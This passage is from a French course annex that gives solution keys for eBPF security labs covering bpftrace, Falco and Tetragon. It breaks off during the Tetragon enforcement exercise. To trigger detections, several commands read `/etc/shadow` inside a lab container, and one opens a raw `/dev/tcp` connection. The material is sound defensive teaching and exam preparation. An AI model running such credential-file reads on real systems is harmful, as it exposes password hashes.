# Annexe E : Corrigés des TP et de l'examen

<!-- ESSENTIEL:DEBUT -->
## En bref

Cette annexe fournit des corrigés détaillés pour les six travaux pratiques et pour l'examen blanc du module 9. Elle privilégie la **démarche**, les **preuves attendues** et l'**analyse des limites** plutôt qu'une sortie unique. Les résultats numériques, les noms de règles, les champs JSON et les options des outils varient selon les versions de Falco, Tetragon, Cilium, `bpftrace`, de la chart Helm et du noyau : notez toujours les versions utilisées et justifiez vos écarts. - **Preuve avant outil** : une commande sans sortie observée, sans test négatif ou sans interprétation ne rapporte pas tous les points. Le correcteur cherche une preuve reproductible, pas une capture d'écran isolée.
- **Nommage et périmètre** : les noms de pods, namespaces et politiques utilisés ici sont des exemples. Adaptez-les à votre cluster et conservez-les dans vos manifestes.
- **Horodatage** : les rapports d'incident sont rédigés en **UTC** avec le format `AAAA-MM-JJTHH:MM:SSZ`. Les heures locales, les décalages NTP et les anomalies de collecte doivent être explicités, pas masqués.
- **Versions** : documentez au minimum `uname -r`, la version de `bpftrace`, les versions des charts et les versions des images. Un résultat valable sur un noyau donné peut échouer sur un autre.
- **Barème de l'examen** : partie 1, 10 questions × 2 points = 20 ; partie 2, 5 exercices × 12 points = 60 ; partie 3, cas d'incident = 20. Total 100, seuil de réussite 67/100.

## Parcours du chapitre

- E.1 Conventions de correction et barème
- E.2 Corrigé du TP 1 : BTF, `bpftool`, `bpftrace`, coût et nettoyage
- E.3 Corrigé du TP 2 : Observabilité, appels système, cgroup et réseau
- E.4 Corrigé du TP 3 : Falco, règle, exception et non-blocage
- E.5 Corrigé du TP 4 : Tetragon : observation et enforcement
- E.6 Corrigé du TP 5 : Cilium, Hubble, L3/L4, L7/DNS et WireGuard
- E.7 Corrigé du TP 6 : Chaîne d'attaque, détection croisée, confinement et rapport
- E.8 Examen : Partie 1 : corrigé des questions courtes
- E.9 Examen : Partie 2 : corrigés des exercices pratiques
- E.10 Examen : Partie 3 : corrigé du cas d'incident (20 points)
- E.11 Barème synthétique et pièges de notation
<!-- ESSENTIEL:FIN -->

<!-- DETAIL:DEBUT -->
Cette annexe fournit des corrigés détaillés pour les six travaux pratiques et pour l'examen blanc du module 9. Elle privilégie la **démarche**, les **preuves attendues** et l'**analyse des limites** plutôt qu'une sortie unique. Les résultats numériques, les noms de règles, les champs JSON et les options des outils varient selon les versions de Falco, Tetragon, Cilium, `bpftrace`, de la chart Helm et du noyau : notez toujours les versions utilisées et justifiez vos écarts.

> **Avertissement**
> Les corrigés sont destinés à un laboratoire isolé ou à une préparation d'examen. N'exécutez jamais les commandes destructives, les politiques d'enforcement ou les règles de quarantaine sur un cluster de production sans revue, sauvegarde, test négatif et plan de retour arrière. Ne copiez jamais un jeton réel, un secret ou une donnée personnelle dans un rapport ; dans les exemples ci-dessous, les secrets sont tronqués, remplacés par un canari ou représentés par leur empreinte.

## E.1 Conventions de correction et barème

- **Preuve avant outil** : une commande sans sortie observée, sans test négatif ou sans interprétation ne rapporte pas tous les points. Le correcteur cherche une preuve reproductible, pas une capture d'écran isolée.
- **Nommage et périmètre** : les noms de pods, namespaces et politiques utilisés ici sont des exemples. Adaptez-les à votre cluster et conservez-les dans vos manifestes.
- **Horodatage** : les rapports d'incident sont rédigés en **UTC** avec le format `AAAA-MM-JJTHH:MM:SSZ`. Les heures locales, les décalages NTP et les anomalies de collecte doivent être explicités, pas masqués.
- **Versions** : documentez au minimum `uname -r`, la version de `bpftrace`, les versions des charts et les versions des images. Un résultat valable sur un noyau donné peut échouer sur un autre.
- **Barème de l'examen** : partie 1, 10 questions × 2 points = 20 ; partie 2, 5 exercices × 12 points = 60 ; partie 3, cas d'incident = 20. Total 100, seuil de réussite 67/100.

| Épreuve | Durée ou format | Attendu principal |
|---|---|---|
| TP 1 | VM, root, BTF | BTF, `execve`/`openat`, coût, test négatif, nettoyage |
| TP 2 | VM, root, BTF, 2 vCPU | Comptage, comparaison `strace`, cgroup, réseau, `runqlat` |
| TP 3 | kind + Helm | Falco `modern_ebpf`, règle, exception, non-blocage |
| TP 4 | kind + Tetragon | Observation exec/fichier/réseau, `Sigkill`, rollback |
| TP 5 | kind 2 nœuds + Cilium | L3/L4, L7, DNS, refus Hubble, WireGuard |
| TP 6 | kind + Falco/Tetragon/Cilium | Chaîne d'attaque, corrélation, preuves, quarantaine |
| Examen | 2 h, 100 points | Questions, exercices, cas d'incident |

## E.2 Corrigé du TP 1 : BTF, `bpftool`, `bpftrace`, coût et nettoyage

### E.2.1 Ce qui est attendu

Le TP vérifie quatre compétences : **lire BTF et inventorier** les objets eBPF sans les modifier ; **tracer** `execve` et `openat` avec un filtre noyau ; **mesurer** le coût d'une sonde sur un chemin chaud en comparant agrégation et émission par événement ; **prouver** un cas négatif et nettoyer sans toucher aux programmes des autres agents.

### E.2.2 Vérification de l'environnement

```bash
uname -r
test -r /sys/kernel/btf/vmlinux && ls -lh /sys/kernel/btf/vmlinux
sudo bpftool version
bpftrace --version
cat /proc/sys/kernel/unprivileged_bpf_disabled
```

Résultats attendus :

- Le fichier `/sys/kernel/btf/vmlinux` existe et fait typiquement quelques mégaoctets. Son absence empêche les sondes modernes fondées sur CO-RE ; elle doit être signalée comme blocage, pas contournée par un kprobe au hasard.
- `unprivileged_bpf_disabled` vaut `1` ou `2` sur un hôte durci. La valeur `2` est définitive pour la vie du noyau ; `0` est un risque à documenter.
- Les versions sont notées dans le rapport. La syntaxe des arguments de tracepoint et le support de `bpftrace` varient selon la version.

Inventaire en lecture seule :

```bash
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format c | head -20
sudo bpftool prog list | head -20
sudo bpftool map list | head -20
```

Le premier affichage contient des types C (`typedef`, `struct`). Les deux suivants montrent des lignes avec `id`, `type`, `name`, `tag`, `load_time` pour les programmes, et `id`, `name`, `type`, `key_size`, `value_size`, `max_entries` pour les maps. **Piège** : les programmes listés ne sont pas tous les vôtres ; ne les détachez jamais. `bpftool prog list` est en lecture seule, contrairement à `detach`.

### E.2.3 Tracer `execve` puis `openat` avec un filtre noyau

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_execve
{
  printf("%-6d %-16s %s\n", pid, comm, str(args->filename));
}'
```

Dans un autre terminal, exécutez `ls -l /etc/hostname`, puis arrêtez `bpftrace` avec `Ctrl-C`.

- `tracepoint:syscalls:sys_enter_execve` est un point d'entrée stable déclaré par le noyau ; il évite de dépendre d'un symbole interne.
- `pid` est le PID du processus qui appelle le hook ; `comm` est son nom court **avant** l'exécution. Pour `ls`, on observe souvent `comm=bash` et `args->filename` égal à `/usr/bin/ls` (ou le chemin résolu par le shell). C'est le piège classique : filtrer sur `comm == "ls"` ne montre rien au moment de l'entrée.
- `str(args->filename)` convertit le pointeur utilisateur en chaîne lisible. Sans `str()`, on afficherait une adresse.
- D'autres processus de l'hôte peuvent apparaître ; c'est normal, le tracepoint est global à cet instant. Le filtre éventuel doit être évalué dans le noyau.

Puis :

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "cat"/
{
  printf("%d %s %s flags=%d\n", pid, comm, str(args->filename), args->flags);
}'
```

Dans un autre terminal : `cat /etc/hostname >/dev/null`. On doit voir l'ouverture de `/etc/hostname` avec `comm=cat`. Testez aussi :

```bash
sudo bpftrace -l 'tracepoint:syscalls:*open*'
```

Selon la libc et l'architecture, un programme peut utiliser `openat`, `openat2` ou `open`. Une sortie vide sur un seul hook ne prouve donc pas qu'un fichier n'a pas été ouvert. Le filtre `/comm == "cat"/` s'exécute dans le noyau : les événements des autres processus ne sont pas copiés vers l'espace utilisateur, mais le hook reste attaché globalement.

### E.2.4 Mesurer le coût de la sonde

Compilez le benchmark fourni dans le module 1, puis mesurez trois fois la référence :

```bash
gcc -O2 -o /tmp/lab-openbench /tmp/lab-openbench.c
for run in 1 2 3; do
  start=$(date +%s%N)
  /tmp/lab-openbench
  end=$(date +%s%N)
  echo "baseline $(( (end - start) / 1000000 )) ms"
done
```

Le benchmark exécute 200 000 `openat("/dev/null")` suivis de `close`. Mesurez ensuite avec une agrégation dans le noyau :

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "lab-openbench"/
{
  @opens = count();
}' > /tmp/lab-bpftrace.out 2>&1 &
BPF_PID=$!
sleep 1
start=$(date +%s%N)
/tmp/lab-openbench
end=$(date +%s%N)
echo "avec eBPF $(( (end - start) / 1000000 )) ms"
sudo kill -INT "$BPF_PID"
wait "$BPF_PID" 2>/dev/null || true
cat /tmp/lab-bpftrace.out
```

**Lecture attendue** :

| Élément | Attendu | Commentaire |
|---|---|---|
| Compteur final | `@opens: 200000` ou `1999xx` | Une perte de quelques unités peut venir d'un attachement tardif ou d'un appel non compté ; un écart massif doit être expliqué |
| Durée avec eBPF | Supérieure à la référence | Le hook et le compteur ajoutent un coût, même sans émission par occurrence |
| Delta | Quelques dizaines de ms à quelques dixièmes de seconde sur VM | Très variable selon CPU, version de `bpftrace`, charge et fréquence ; ne pas mémoriser un chiffre unique |
| Perte | Aucune ou très faible sous faible charge | Un compteur agrégé ne garantit pas zéro perte si le producteur sature le buffer ou si le consommateur est bloqué |

Le point essentiel est la comparaison des modes d'émission. Remplacez `@opens = count()` par un `printf` par événement : le surcoût augmente fortement, car chaque occurrence traverse le ring buffer, réveille l'espace utilisateur et subit un formatage. Pour un chemin chaud, on agrège dans le noyau ou on filtre plus étroitement avant émission.

Un filtre plus étroit, par exemple `str(args->filename) == "/dev/null"`, réduit le travail de filtrage utile et le volume remonté, mais **ne supprime pas le coût du hook** : le tracepoint reste appelé pour chaque `openat` du système. De même, `count()` réduit le volume mais le noyau exécute toujours le programme sur chaque appel filtré.

**Limites de la mesure** : charge synthétique, machine partagée, fréquence CPU variable, cache chaud/froid, bruit d'ordonnancement, résolution de `date`, et surcoût de `bpftrace` lui-même. Répétez les mesures, comparez les médianes et documentez la variance. Ne concluez pas d'un seul essai que le surcoût est « nul » ou « négligeable » pour une application de trading.

### E.2.5 Preuve négative, privilèges et nettoyage

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "jamais-ce-processus"/
{
  printf("ne doit jamais s afficher\n");
}'
# Dans un autre terminal : cat /etc/hostname
```

Aucune ligne ne doit s'afficher : le filtre noyau fonctionne. Testez ensuite sans privilèges :

```bash
sudo -u nobody bpftrace -e 'BEGIN { printf("test\n"); }'
```

Attendez-vous à un échec (`EPERM`, `BPF requires CAP_BPF`, etc.). Si le test réussit, vérifiez `unprivileged_bpf_disabled` et les capacités : le système n'est pas durci comme supposé.

Nettoyage :

```bash
pgrep -a bpftrace || echo "aucun bpftrace restant"
rm -f /tmp/lab-openbench /tmp/lab-openbench.c /tmp/lab-bpftrace.out
```

Ne supprimez aucun autre programme eBPF. Critères de réussite : BTF et versions notés, `execve` et `openat` observés avec les bons champs, compteur proche de 200 000, delta mesuré et interprété, test négatif du filtre et des privilèges, aucun `bpftrace` résiduel.

### E.2.6 Erreurs fréquentes

1. **Filtrer sur `comm == "ls"` dans `sys_enter_execve`** : au moment de l'entrée, le processus est encore le shell père. Le nom cible est dans `args->filename`.
2. **Oublier `str()`** : affichage d'une adresse au lieu du chemin.
3. **Utiliser `openat` comme seul hook** : `openat2` ou `open` peut être utilisé selon la libc.
4. **Confondre compteur et absence de perte** : un compteur dans le noyau réduit le trafic, mais un ring buffer saturé perd toujours des événements.
5. **Supprimer un programme inconnu** : `bpftool prog list` inclut les agents de sécurité et le réseau ; ne touchez qu'à vos objets.
6. **Comparer un `printf` par événement à `strace` ou à un compteur** : vous mesurez surtout le transport et l'affichage.

## E.3 Corrigé du TP 2 : Observabilité, appels système, cgroup et réseau

### E.3.1 Ce qui est attendu

Le TP demande de **corréler** trois familles de signaux sans agent lourd : comptage d'appels système, identité cgroup et connexions réseau ; de **comparer** eBPF à `strace` ; de mesurer la pression d'ordonnancement avant/après charge ; et de fournir des preuves négatives.

### E.3.2 Comptage `strace` contre `bpftrace`

Préparez la charge :

```bash
cat > /tmp/lab-open.py <<'PY'
import os, time
for _ in range(1000):
    fd = os.open("/dev/null", os.O_RDONLY)
    os.close(fd)
time.sleep(2)
PY
```

Référence temporelle :

```bash
for run in 1 2 3; do
  start=$(date +%s%N)
  python3 /tmp/lab-open.py
  end=$(date +%s%N)
  echo "python baseline $(( (end - start) / 1000000 )) ms"
done
```

Comparez les comptes :

```bash
strace -f -e trace=openat -o /tmp/lab-strace.log python3 /tmp/lab-open.py
grep -c '"/dev/null"' /tmp/lab-strace.log

sudo bpftrace -c 'python3 /tmp/lab-open.py' -e '
tracepoint:syscalls:sys_enter_openat
/str(args->filename) == "/dev/null"/
{
  @opens = count();
}'
```

**Résultat attendu** : les deux comptes sont proches de **1 000**. Un écart de quelques unités est acceptable s'il est expliqué (ouverture par un autre processus pendant la fenêtre, appel différent, filtre trop strict, libc utilisant `openat2`). Un écart de plusieurs centaines doit être investigué avec `bpftrace -l 'tracepoint:syscalls:*open*'`.

**Comparaison de coût** : `strace` utilise `ptrace` et arrête le processus suivi à chaque entrée/sortie d'appel système ; le compteur `bpftrace` reste dans le noyau et ne remonte qu'un résumé. Mesurez les durées autour de chaque commande sur plusieurs essais et comparez les médianes. Ne comparez pas un `bpftrace` qui émet un `printf` par événement : le coût observé serait dominé par le ring buffer et l'affichage.

### E.3.3 Corréler PID, cgroup et pod

```bash
python3 /tmp/lab-open.py &
PY_PID=$!
sleep 0.3
cat /proc/$PY_PID/cgroup
wait $PY_PID
```

La chaîne `0::/...` indique le cgroup v2. Sur Kubernetes, cherchez `kubepods` et l'identifiant de conteneur ; sur un service systemd, le scope correspondant. Le PID est un PID **hôte** tant qu'on reste dans le namespace de PID initial ; dans un conteneur, le PID applicatif peut différer.

**Piège important** : un PID peut être réutilisé après la mort du processus. Ne l'utilisez pas comme clé durable sans son `start_time` (champ 22 de `/proc/<pid>/stat`) ou sans l'`exec_id` de Tetragon. Pour un pod, la clé robuste est le couple `pod UID` + `container ID`, complété par le PID hôte et le cgroup.

### E.3.4 Observer les connexions réseau

```bash
python3 -m http.server 8080 --bind 127.0.0.1 >/tmp/lab-http.log 2>&1 &
HTTP_PID=$!
sudo timeout 10 /usr/share/bcc/tools/tcpconnect -t > /tmp/lab-tcp.out 2>&1 &
TCP_PID=$!
sleep 1
curl -s -o /dev/null -w 'http_code=%{http_code} time=%{time_total}s\n' http://127.0.0.1:8080/
sleep 1
kill "$TCP_PID" 2>/dev/null || true
cat /tmp/lab-tcp.out
```

Attendu : une ligne avec le PID de `curl`, `curl`, l'adresse `127.0.0.1` et le port `8080`. Si votre version de BCC ignore le loopback, ciblez une adresse joignable du lab ou utilisez le fallback :

```bash
sudo bpftrace -c 'curl -s -o /dev/null http://127.0.0.1:8080/' -e '
kprobe:tcp_connect
{
  @[comm] = count();
}'
```

Le fallback ne donne pas les adresses mais prouve que `tcp_connect` a été appelé ; attendez une entrée `curl` à 1 (ou plus si retry).

**Preuve négative** : arrêtez le serveur (`kill "$HTTP_PID"`), relancez la capture et n'exécutez aucun `curl` pendant quelques secondes : aucune nouvelle ligne `curl` ne doit apparaître. En revanche, un `curl` vers un port fermé déclenche encore `tcp_connect` : l'événement prouve une **tentative**, pas une connexion réussie. Pour prouver le succès, corrélez avec `sys_exit_connect` (code de retour) ou avec le code HTTP et les logs serveur.

### E.3.5 Pression d'ordonnancement avec `runqlat`

```bash
sudo /usr/share/bcc/tools/runqlat -m 5 1 > /tmp/lab-runqlat-idle.txt 2>&1
for i in $(seq 1 "$(nproc)"); do yes > /dev/null & done
YES_PIDS=$(jobs -p)
sudo /usr/share/bcc/tools/runqlat -m 5 1 > /tmp/lab-runqlat-stress.txt 2>&1
kill $YES_PIDS 2>/dev/null || true
cat /tmp/lab-runqlat-idle.txt
cat /tmp/lab-runqlat-stress.txt
```

`runqlat -m 5 1` échantillonne pendant 5 secondes et affiche un histogramme en millisecondes du temps d'attente dans la file d'ordonnancement. Attendu : l'idle est concentré près de zéro ; sous charge, la distribution se décale vers la droite et la queue p99 augmente. **Limites** : sur une VM avec beaucoup de vCPU ou peu de charge, l'effet peut être faible ; adaptez le nombre de processus `yes`. `runqlat` mesure la pression d'ordonnancement, pas la latence réseau, disque ou applicative.

### E.3.6 Nettoyage, erreurs fréquentes et validation

```bash
kill "$HTTP_PID" 2>/dev/null || true
pkill -f '^yes$' 2>/dev/null || true
pgrep -a bpftrace || echo "aucun bpftrace restant"
rm -f /tmp/lab-open.py /tmp/lab-http.log /tmp/lab-strace.log /tmp/lab-tcp.out \
      /tmp/lab-runqlat-idle.txt /tmp/lab-runqlat-stress.txt
```

Erreurs fréquentes :

1. **Comparer les comptes sans vérifier le hook** : `openat2` non tracé, filtre de chemin trop strict ou charge qui commence avant l'attachement de `bpftrace`.
2. **Confondre tentative et succès réseau** : `tcp_connect` est appelé même si le port est fermé ou si le serveur ne répond pas.
3. **Utiliser `pid` comme label de métrique** : cardinalité explosive et données inexploitables ; gardez le PID pour l'investigation, pas pour l'agrégation durable.
4. **Oublier les processus de charge** : des `yes` laissés en arrière-plan faussent les mesures suivantes et consomment le CPU du lab.
5. **Croire que `runqlat` mesure tout** : ce n'est que l'attente d'ordonnancement.

Critères de réussite : comptes cohérents autour de 1 000, comparaison de durée argumentée, PID corrélé à un cgroup, connexion observée avec destination, preuve négative sans trafic, histogrammes idle/stress comparés, aucun processus résiduel.

## E.4 Corrigé du TP 3 : Falco, règle, exception et non-blocage

### E.4.1 Ce qui est attendu

Le TP valide le déploiement de Falco avec la sonde **`modern_ebpf`**, la détection d'un shell interactif, une règle personnalisée de lecture de fichier sensible, une exception étroite pour un binaire légitime, la preuve que Falco **n'a pas bloqué** l'action, et le nettoyage. Falco est un moteur de détection : par défaut il **alerte** sans empêcher l'appel système. Une réponse active nécessite une brique séparée (Falco Talon, opérateur, automatisation) qui doit être testée et gouvernée.

### E.4.2 Déploiement et vérification du driver

Le valeurs du module 3 créent le cluster kind, installent la chart avec `driver.kind: modern_ebpf`, activent `tty: true` pour des logs non bufferisés et chargent une règle custom :

```yaml
driver:
  kind: modern_ebpf
tty: true
falco:
  json_output: false
  priority: debug
customRules:
  lab-rules.yaml: |-
    - rule: Read Sensitive File in Container Lab
      desc: Détecte la lecture de /etc/shadow par un processus conteneurisé
      condition: >
        evt.type in (open, openat, openat2)
        and evt.is_open_read=true
        and fd.name=/etc/shadow
        and container
      output: >
        Sensitive file read (user=%user.name process=%proc.name
        cmdline=%proc.cmdline file=%fd.name container=%container.name
        image=%container.image.repository)
      priority: WARNING
      tags: [filesystem, mitre_credential_access]
      exceptions:
        - name: trusted_reader
          fields: [proc.name, container.name]
          comps: [=, =]
          values:
            - [legit-cat, lab-falco]
```

Vérifications :

```bash
kubectl -n falco rollout status ds/falco --timeout=180s
kubectl -n falco get pods -o wide
kubectl -n falco logs ds/falco -c falco --tail=100 \
  | grep -iE 'driver|modern|loading rules|lab-rules|error|drop' || true
kubectl -n falco logs -f -l app.kubernetes.io/name=falco -c falco
```

Le pod doit être `Running` et les logs doivent mentionner le driver effectif et le chargement de `lab-rules.yaml`. Si `modern_ebpf` échoue, lisez l'erreur exacte (BTF absent, noyau trop ancien, chart incompatible, échec de chargement des programmes). Le repli `auto` ou `kmod` peut être documenté, mais il ne valide pas l'objectif `modern_ebpf` sans justification explicite.

**Point de vigilance** : `customRules` crée un ConfigMap monté dans `/etc/falco/rules.d/` selon la chart. Les règles par défaut restent actives ; une alerte par défaut sur `/etc/shadow` peut apparaître en plus de votre règle custom. Filtrez les preuves sur `Read Sensitive File in Container Lab` pour évaluer votre règle, sans ignorer les autres alertes.

### E.4.3 Shell interactif et règle personnalisée

```bash
kubectl run lab-falco --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl wait --for=condition=Ready pod/lab-falco --timeout=120s
kubectl exec -it lab-falco -- /bin/sh
# dans le shell : id; cat /etc/hostname; exit
```

`kubectl exec -it` alloue un TTY ; la règle par défaut « Terminal shell in container » attend un shell avec `proc.tty != 0`. Attendu : une alerte de priorité `Notice` avec `container=lab-falco` et le shell (`sh`). Test négatif :

```bash
kubectl exec lab-falco -- /bin/sh -c 'id'
```

Sans `-t`, il n'y a pas de terminal alloué : cette règle ne doit pas se déclencher. Le nom exact de la règle et sa condition peuvent varier selon la chart/version ; notez la règle réellement déclenchée.

Déclenchez la règle custom :

```bash
kubectl exec lab-falco -- cat /etc/shadow
echo "exit_code=$?"
kubectl exec lab-falco -- cat /etc/hostname
```

- Attendu : alerte `Read Sensitive File in Container Lab`, priorité `WARNING`, avec `process=cat`, `file=/etc/shadow`, `container=lab-falco`.
- Le contenu de `/etc/shadow` peut s'afficher dans le lab et `exit_code=0` si le processus est root dans le conteneur : **Falco n'a pas bloqué**. Si vous exécutez avec un utilisateur non root, l'ouverture peut échouer (`Permission denied`) ; la tentative d'ouverture doit tout de même être observée si la règle cible l'événement d'ouverture et non le succès. Ne mettez pas `evt.arg.res=0` dans une règle de détection d'intention, sous peine de rater les tentatives refusées.
- `cat /etc/hostname` ne doit pas déclencher la règle custom : le chemin ne correspond pas.

### E.4.4 Exception étroite et test « voisin »

```bash
kubectl exec lab-falco -- cp /bin/cat /tmp/legit-cat
kubectl exec lab-falco -- /tmp/legit-cat /etc/shadow >/dev/null
echo "legit_exit=$?"
kubectl exec lab-falco -- cat /etc/shadow >/dev/null
```

L'exception `trusted_reader` compare `proc.name` et `container.name` à `legit-cat` et `lab-falco`. Comme le binaire copié s'appelle `legit-cat`, l'alerte custom ne doit pas apparaître pour `/tmp/legit-cat`. Le `cat` standard dans le même conteneur doit **toujours** déclencher l'alerte : c'est le test voisin qui prouve que l'exception n'est pas trop large.

**Portée et expiration** : une exception doit préciser les champs les plus étroits possibles (binaire, namespace, conteneur, chemin, arguments, utilisateur) et être associée à un ticket, un propriétaire, une justification et une date de revue/expiration. Un nom de binaire seul peut être usurpé ; un namespace seul est trop large. L'expiration peut être gérée par le processus de changement et, si votre version de Falco le permet, par une désactivation planifiée ou une condition temporelle vérifiée ; ne supposez pas qu'un champ d'expiration natif existe sans le tester. Une exception permanente et non revue devient un angle mort.

### E.4.5 Preuve de non-blocage, pertes et nettoyage

- Falco ne bloque pas : le code de sortie de `cat /etc/shadow` est celui de la commande (souvent 0 en root), et l'alerte est produite en parallèle. Pour prouver la non-altération, comparez aussi le hash ou la taille du contenu avant/après.
- Vérifiez les erreurs de chargement et les pertes :

```bash
kubectl -n falco logs ds/falco -c falco --tail=300 \
  | grep -iE 'error|fail|drop|lost|rule|loaded|driver' || true
# Si le webserver de métriques est actif, récupérez /metrics via un port-forward vers un pod Falco
```

Les noms de métriques varient ; cherchez les compteurs d'événements, de drops et d'erreurs de chargement. `drops=0` côté Falco ne prouve pas que le SIEM a tout reçu : vérifiez aussi la sortie, le collecteur et sa file.

Nettoyage :

```bash
kubectl delete pod lab-falco --ignore-not-found
helm uninstall falco -n falco
kubectl delete namespace falco --ignore-not-found
kind delete cluster --name lab-falco
rm -f /tmp/lab-falco-values.yaml
```

### E.4.6 Erreurs fréquentes et validation

1. **Driver non vérifié** : croire que `driver.kind: modern_ebpf` est actif alors que le pod a basculé sur un autre driver ou échoue.
2. **Exception trop large** : exempter tout le namespace ou tout `cat`, ce qui masque l'attaquant.
3. **Exception sans test voisin** : conclure qu'elle est étroite sans vérifier qu'un autre processus déclenche encore.
4. **Confondre Falco et blocage** : Falco alerte ; l'absence de blocage est normale, pas un bug.
5. **Ignorer les règles par défaut** : l'alerte observée peut venir d'une règle par défaut et non de la règle custom.
6. **Ne pas vérifier les pertes** : une alerte reçue ne signifie pas que toutes les alertes ont été reçues.

Critères de réussite : Falco `modern_ebpf` opérationnel, alerte shell interactif et test sans TTY négatif, alerte custom, code de sortie cohérent, exception étroite avec test voisin, test négatif sur un autre fichier, vérification des drops/erreurs, nettoyage complet. La validation du TP ne dépend pas de la présence de Falco Talon : ce dernier n'est pas demandé.

## E.5 Corrigé du TP 4 : Tetragon : observation et enforcement

### E.5.1 Ce qui est attendu

Le TP vérifie l'installation de Tetragon, la création de politiques d'observation pour `exec`, les accès fichier et les connexions réseau, puis un enforcement `Sigkill` **étroitement ciblé** sur un binaire de test. La preuve doit montrer le cas positif, le cas négatif, l'absence d'impact sur un processus voisin et le retour arrière.

Rappel : `TracingPolicy` est une ressource cluster-scoped ; `TracingPolicyNamespaced` est limitée à un namespace mais ne dispense pas d'un sélecteur de pod ou de binaire précis. Une politique d'observation avec `Post` ne bloque pas ; `Sigkill` tue le processus au moment du hook, ce qui n'annule pas nécessairement un effet déjà commencé.

### E.5.2 Installation et pod de test

```bash
kind create cluster --name lab-tetragon
helm repo add cilium https://helm.cilium.io/
helm repo update
helm install tetragon cilium/tetragon -n kube-system
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
kubectl get crd | grep -i tracingpolicy
kubectl run lab-tetragon --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl wait --for=condition=Ready pod/lab-tetragon --timeout=120s
```

Attendu : CRD `tracingpolicies.cilium.io` et `tracingpoliciesnamespaced.cilium.io` présentes ; pod Tetragon prêt. Pour le flux d'événements, dans un autre terminal :

```bash
kubectl exec -n kube-system ds/tetragon -c tetragon -- \
  tetra getevents -o compact --pods lab-tetragon
```

Si `tetra` n'est pas dans le conteneur, installez la CLI sur l'hôte et lisez le flux JSON de `export-stdout` :

```bash
kubectl logs -n kube-system -l app.kubernetes.io/name=tetragon -c export-stdout -f \
  | tetra getevents -o compact --pods lab-tetragon
```

En cas de `CrashLoopBackOff`, lisez `kubectl -n kube-system logs ds/tetragon -c tetragon --tail=100` : BTF absent, noyau trop ancien et programmes BPF trop volumineux sont les causes fréquentes.

### E.5.3 Observer les exécutions de processus

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-observe
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-exec"]
          matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-exec-observe.yaml
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-exec-ok\n" > /tmp/lab-exec; chmod +x /tmp/lab-exec'
kubectl exec lab-tetragon -- /tmp/lab-exec
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-ok\n" > /tmp/lab-ok; chmod +x /tmp/lab-ok; /tmp/lab-ok'
```

- `matchArgs` filtre l'argument 0, le chemin passé à `execve`, et `Post` produit un événement sans bloquer.
- Attendu : un événement `process_kprobe`/`exec` pour `sys_execve` avec `/tmp/lab-exec`, le pod `lab-tetragon`, le processus et son parent ; le script affiche `lab-exec-ok`.
- `/tmp/lab-ok` ne doit pas produire d'événement de cette politique : c'est le test négatif du sélecteur.
- Si le chargement échoue, vérifiez `kubectl describe tracingpolicy lab-exec-observe`. Selon l'architecture et le noyau, il peut falloir utiliser le symbole explicite `__x64_sys_execve` (x86_64) ou `__arm64_sys_execve` (arm64) avec `syscall: false` ; adaptez et documentez.

### E.5.4 Observer les accès fichier et les connexions réseau

Politique fichier :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-file-observe
spec:
  kprobes:
    - call: "security_file_permission"
      syscall: false
      return: true
      args:
        - index: 0
          type: "file"
        - index: 1
          type: "int"
      returnArg:
        index: 0
        type: "int"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/etc/shadow"]
            - index: 1
              operator: "Equal"
              values: ["4"]
          matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-file-observe.yaml
kubectl exec lab-tetragon -- cat /etc/shadow >/dev/null
echo "shadow_exit=$?"
kubectl exec lab-tetragon -- cat /etc/hostname >/dev/null
```

`security_file_permission` est un hook de vérification des permissions ; `MAY_READ` vaut `4`. `return: true` permet de capturer l'issue. Attendu : événement fichier pour `cat` et `/etc/shadow`, `shadow_exit=0` en root dans l'image ; pas d'événement pour `/etc/hostname`. **Pièges** : le chemin résolu peut différer dans un overlay ou un montage ; une lecture peut générer plusieurs événements ; si `/etc/shadow` est absent de l'image, la politique ne matche rien. Vérifiez avec `ls -l /etc/shadow` et adaptez.

Politique réseau :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-net-observe
spec:
  kprobes:
    - call: "tcp_connect"
      syscall: false
      args:
        - index: 0
          type: "sock"
      selectors:
        - matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-net-observe.yaml
kubectl exec lab-tetragon -- bash -c \
  'timeout 2 bash -c "exec 3<>/dev/tcp/1.1.1.1/80" || true'
kubectl exec lab-tetragon -- sleep 1
```

Attendu : un événement réseau avec le pod, le processus `bash` et la destination `1.1.1.1:80` ; `sleep 1` n'en produit pas. La politique est globale et capture les connexions de tous les processus de l'hôte : acceptable sur kind pour le TP, à remplacer en production par un sélecteur de pod/namespace, un filtre de binaire ou une politique Cilium. Même si le réseau refuse la sortie, l'appel `tcp_connect` a eu lieu : l'événement prouve la tentative, pas le succès.

### E.5.5 Enforcement ciblé, preuve de non-impact et rollback

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-enforce
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Sigkill
```

```bash
kubectl apply -f /tmp/lab-exec-enforce.yaml
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho should-not-run\n" > /tmp/lab-deny; chmod +x /tmp/lab-deny'
